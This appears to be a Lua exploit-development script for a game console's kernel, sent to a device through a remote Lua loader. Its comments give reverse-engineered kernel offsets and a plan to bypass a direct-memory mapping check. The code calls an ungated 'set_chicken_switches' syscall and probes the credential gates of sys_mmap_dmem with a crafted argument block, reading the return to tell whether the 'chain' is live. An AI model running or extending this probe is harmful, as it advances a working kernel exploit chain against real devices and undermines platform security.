-- NEW LEAD (2026-12-07): set_chicken_switches(643) ungated OR-write into proc+0xA34; bit0 bypasses the
-- sys_mmap_dmem(0x274) "multiple VA mappings" reject (0x805d4340 LABEL_96). WebKit was blocked at the
-- authid whitelist sub_808119C0 ("nonsecure WebCore can't map DMEM"); the GAME process has a different
-- authid and may pass. DECISIVE SIGNAL (gate-first, non-destructive): a minimal sys_mmap_dmem call ->
--   ret/errno 1  = blocked by a cred gate (nonsecure/priv)   -> chain dead for game too
--   ret/errno 22 = passed all 3 cred gates, failed param validation -> CHAIN LIVE, pursue the map
-- uap (handler sys_mmap_dmem 0x80ce5020, a2=uap): +0 directMemStart(in)/addr(out), +8 len, +16 name(-1),
-- +24 prot, +32 flags, +40 alignment.
-- Run: python3 ../remote_lua_loader/payloads/send_lua.py 192.168.48.93 9026 dmem_chicken.lua
syscall.resolve({ getpid=20, getuid=24, set_chicken_switches=0x283, mmap_dmem=0x274 })

local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end

function main()
  print(string.format("[DMC] pid=%d uid=%d fw=%s", num(syscall.getpid()), num(syscall.getuid()), tostring(FW_VERSION)))

  -- 1) ungated chicken-switch write (OR bit0 into proc+0xA34)
  local cs = num(syscall.set_chicken_switches(1))
  print(string.format("[DMC] set_chicken_switches(1) ret=%d err=%s  (0 => ungated per-proc policy write ok)", cs, errs()))

  -- 2) gate-first reachability of sys_mmap_dmem from the game process
  local uap = memory.alloc(0x40); for i=0,7 do memory.write_qword(uap+i*8,0) end
  memory.write_qword(uap+0x00, 0)            -- directMemStart (0 = let it fail param-validation if gates pass)
  memory.write_qword(uap+0x08, 0x4000)       -- len
  memory.write_dword(uap+0x10, 0xffffffff)   -- name = -1
  memory.write_dword(uap+0x18, 3)            -- prot RW
  memory.write_dword(uap+0x20, 0)            -- flags
  memory.write_qword(uap+0x28, 0x4000)       -- alignment
  local r = num(syscall.mmap_dmem(uap))
  print(string.format("[DMC] mmap_dmem(minimal) ret=%d err=%s", r, errs()))
  print("[DMC]   interpret: err=1 => cred-gated (blocked); err=22 => PASSED gates (CHAIN LIVE); other => inspect")

  -- 3) same but WITHOUT chicken bit effect irrelevant here (this call only probes the cred gates, which
  --    precede the multiple-VA reject). If gates pass, next probe does a real dmem alloc + full map.
end
main()
